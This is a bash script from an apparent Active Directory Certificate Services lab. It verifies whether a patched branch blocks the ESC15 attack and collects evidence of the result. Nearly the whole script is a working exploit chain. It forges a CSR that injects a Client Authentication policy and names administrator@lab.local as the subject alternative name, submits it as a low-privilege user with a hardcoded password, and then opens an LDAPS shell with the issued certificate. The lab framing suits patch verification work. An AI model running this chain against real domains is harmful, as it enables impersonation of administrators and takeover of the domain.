#!/usr/bin/env bash
# Item 73: ESC15 end-to-end and the raw-CSR pair.
#  - raw PKCS#10 carrying the ms Application Policies extension (Client Auth),
#    submitted with certipy-ext req --csr-file; inspect whether the CA kept it.
#  - LDAPS Schannel shell with the existing esc15d.pfx (attribute-path cert):
#    2762 keeps the injected ClientAuth policy, 3932 does not.
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/73-$BR"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
r3_push_ps
: > "$OUT/run.log"
put_kali() { SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null kali@10.0.1.154 "cat > $1" < "$2" 2>/dev/null; }

log "$BR: verify ESC15-V1ESS template app policy is cleared"
push "$DC01_NAME" ps/2C-51-dc01-esc15-clear.ps1
gc "$DC01_NAME" 120000 -Command "& 'C:\lab\2C-51-dc01-esc15-clear.ps1' -Tag '$BR-73'" | tail -6 | tee -a "$OUT/run.log"
pull "$DC01_NAME" "C:\\lab\\export\\2C-esc15-clear-$BR-73.txt" "$OUT/template-state.txt"

log "$BR: build raw CSR with Application Policies ClientAuth (ESS off)"
cat > /tmp/adcs-lab/esc15.cnf <<'EOF'
[req]
distinguished_name = dn
req_extensions = ext
prompt = no
[dn]
CN = alice
[ext]
subjectAltName = @alt
1.3.6.1.4.1.311.21.10 = DER:30:0c:30:0a:06:08:2b:06:01:05:05:07:03:02
[alt]
otherName = 1.3.6.1.4.1.311.20.2.3;UTF8:administrator@lab.local
EOF
put_kali /tmp/r3/$BR/esc15.cnf /tmp/adcs-lab/esc15.cnf
kali "openssl req -new -newkey rsa:2048 -nodes -keyout esc15raw.key -out esc15raw.req -config esc15.cnf > rawgen.txt 2>&1; openssl req -in esc15raw.req -outform DER -out esc15raw.der >> rawgen.txt 2>&1; openssl req -in esc15raw.req -noout -text | grep -A4 -iE 'Application Policies|1.3.6.1.4.1.311.21.10' >> rawgen.txt 2>&1"

log "$BR: submit the raw CSR (byte for byte)"
kali "timeout 180 cep req -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip 10.0.0.10 -ns 10.0.0.10 -target CA01.lab.local -ca LAB-CA01-CA -template ESC15-V1ESS --csr-file /tmp/r3/$BR/esc15raw.der -out esc15raw2 > esc15raw-submit.txt 2>&1; echo RC=\$? >> esc15raw-submit.txt"
kali "grep -aE 'Request ID|Successfully|Got certificate|error|Error|RC=' esc15raw-submit.txt | head -8" | tee -a "$OUT/run.log"
kali "test -s esc15raw2.crt && openssl x509 -in esc15raw2.crt -noout -text > esc15raw2-cert.txt 2>&1; openssl pkcs12 -export -inkey esc15raw.key -in esc15raw2.crt -out esc15raw2.pfx -passout pass: >/dev/null 2>&1"

log "$BR: raw-CSR issued EKU/Application Policies"
kali "grep -aE -A4 'Application Policies|Enhanced Key Usage|1.3.6.1.5.5.7.3.2|1.3.6.1.4.1.311.21.10' esc15raw2-cert.txt | head -24" | tee -a "$OUT/run.log"

log "$BR: LDAPS shell with the attribute-path esc15d cert"
if [ -f "$BASE/evidence/02-config/2C/$BR/esc15d.pfx" ]; then
    put_kali /tmp/r3/$BR/esc15d.pfx "$BASE/evidence/02-config/2C/$BR/esc15d.pfx"
    for cmm in 0x1F 0x4 0x18; do
        set_dc 2 "$cmm" "73-$BR-$cmm" | tail -4 | tee -a "$OUT/run.log"
        kali "printf 'whoami\\nexit\\n' | timeout 120 certipy auth -pfx esc15d.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > ldap-esc15d-$cmm.txt 2>&1; echo RC=\$? >> ldap-esc15d-$cmm.txt"
        log "  CMM $cmm: $(kali "grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return' ldap-esc15d-$cmm.txt | head -2 | tr '\n' ' '")"
    done
else
    log "no esc15d.pfx for $BR in evidence"
fi

pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item73 ESC15 raw-CSR + LDAPS, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- template ---"; cat "$OUT/template-state.txt" 2>/dev/null
  echo "--- raw CSR request ---"; grep -aE 'Request ID|Successfully|Got certificate|RC=' "$OUT/kali/esc15raw-submit.txt" 2>/dev/null
  echo "--- raw CSR issued policies ---"; grep -aE -A6 'Application Policies|Enhanced Key Usage' "$OUT/kali/esc15raw2-cert.txt" 2>/dev/null | head -20
  echo "--- LDAPS with esc15d ---"; for c in 0x1F 0x4 0x18; do echo "[CMM $c]"; grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return|RC=' "$OUT/kali/ldap-esc15d-$c.txt" 2>/dev/null | head -4; done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM73_DONE"
